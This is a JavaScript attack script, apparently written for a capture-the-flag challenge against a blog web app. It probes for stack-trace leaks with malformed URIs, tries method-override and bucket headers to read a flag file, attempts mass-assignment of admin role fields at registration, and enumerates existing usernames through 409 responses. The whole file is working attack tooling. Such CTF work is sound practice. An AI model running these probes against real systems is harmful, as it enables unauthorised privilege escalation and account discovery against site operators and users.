import { req } from './cli.mjs';

const B = '/cos/blog-assets-1250000000/flag-part2.txt';
async function code(path, opts = {}) {
  const r = await req(path, opts);
  const c = (r.text.match(/<Code>([^<]+)<\/Code>/) || [, ''])[1];
  return { s: r.status, c: c || '-', t: r.text.replace(/\s+/g, ' ').slice(0, 120) };
}
const p = (l, x) => console.log(String(x.s).padEnd(4), x.c.padEnd(13), '|', String(l).slice(0, 62).padEnd(64), '|', x.t.slice(0, 70));

console.log('=== A. malformed URI -> stack leak? ===');
for (const u of ['/cos/%', '/cos/%E0%A4%A/x', '/cos/%zz/x', '/api/posts?page_id=%', '/api/posts?page_id=%E0%A4%A',
  '/%', '/api/%', '/cos/blog-assets-1250000000/%', '/cos/blog-assets-1250000000/flag-part2.txt?x=%']) {
  const r = await req(u);
  console.log(String(r.status).padEnd(4), u.padEnd(46), '|', r.text.replace(/\s+/g, ' ').slice(0, 220));
  if (r.text.includes('at ') && r.text.includes('.js')) console.log('   ^^^^^ STACK LEAK');
}

console.log('\n=== B. method override / misc ===');
for (const [n, h] of [['X-HTTP-Method-Override: PUT', { 'X-HTTP-Method-Override': 'PUT' }],
  ['X-Method-Override: POST', { 'X-Method-Override': 'POST' }],
  ['X-Bucket: blog-assets-1250000000', { 'X-Bucket': 'blog-assets-1250000000' }],
  ['X-Cos-Bucket', { 'X-Cos-Bucket': 'blog-assets-1250000000' }]]) {
  p(n, await code(B, { headers: h }));
}

console.log('\n=== C. register mass-assignment field names ===');
const fields = ['role', 'isAdmin', 'isadmin', 'is_admin', 'admin', 'type', 'level', 'privilege', 'privileges',
  'group', 'groups', 'rank', 'power', 'user_type', 'usertype', 'account_type', 'flags', 'scope', 'role_name',
  'roles', 'permissions', 'permission', 'auth', 'authority', 'status', 'verified', 'trust', 'vip', 'superuser'];
for (const f of fields) {
  const u = 'm' + Math.random().toString(36).slice(2, 9);
  const body = { username: u, password: 'Passw0rd!', [f]: f === 'role' || /admin/i.test(f) ? 'admin' : 1 };
  if (f === 'roles' || f === 'permissions' || f === 'privileges' || f === 'groups') body[f] = ['admin'];
  const r = await req('/api/register', { method: 'POST', body });
  const sid = (r.headers['set-cookie'] || '').match(/sid=([0-9a-f]+)/)?.[1];
  let me = { text: '' };
  if (sid) me = await req('/api/me', { sid });
  const role = (me.text.match(/"role":"([^"]*)"/) || [, ''])[1];
  if (role !== 'guest') console.log('  !!!', f, r.status, me.text);
  else process.stdout.write('.');
}
console.log('\n  (all others guest)');

console.log('\n=== D. username existence enumeration (409) ===');
const names = `admin administrator root owner master webmaster sysadmin superadmin superuser boss chief
站主 zhanshu zhanshuizhu suisuinian blog blogowner blogger coinsheep sheep coin coinsheep2026
isctf isctf2026 blog2026 blog_2026 admin2026 admin1 admin_ _admin adminadmin admins admin2
test tester guest user users demo default support help info mail email contact service
kefu kf nmsl root1 toor operator staff team dev developer coder adminblog blogadmin
xiaoman san yue juzi wafeng jiudai zheer midnight cat passersby achen nanqiang
三月 小满 橘子汽水 折耳根 晚风 旧磁带 午夜汽水 楼下的猫 路过的人 阿尘 南墙 一只咸鱼`
  .split(/\s+/).filter(Boolean);

const found = [];
for (const n of names) {
  if (/[^\x00-\x7f]/.test(n)) continue; // non-ascii will 400
  const r = await req('/api/register', { method: 'POST', body: { username: n, password: 'Zz9!pass' + n } });
  if (r.status === 409) found.push(n);
}
console.log('  FOUND existing usernames:', found);
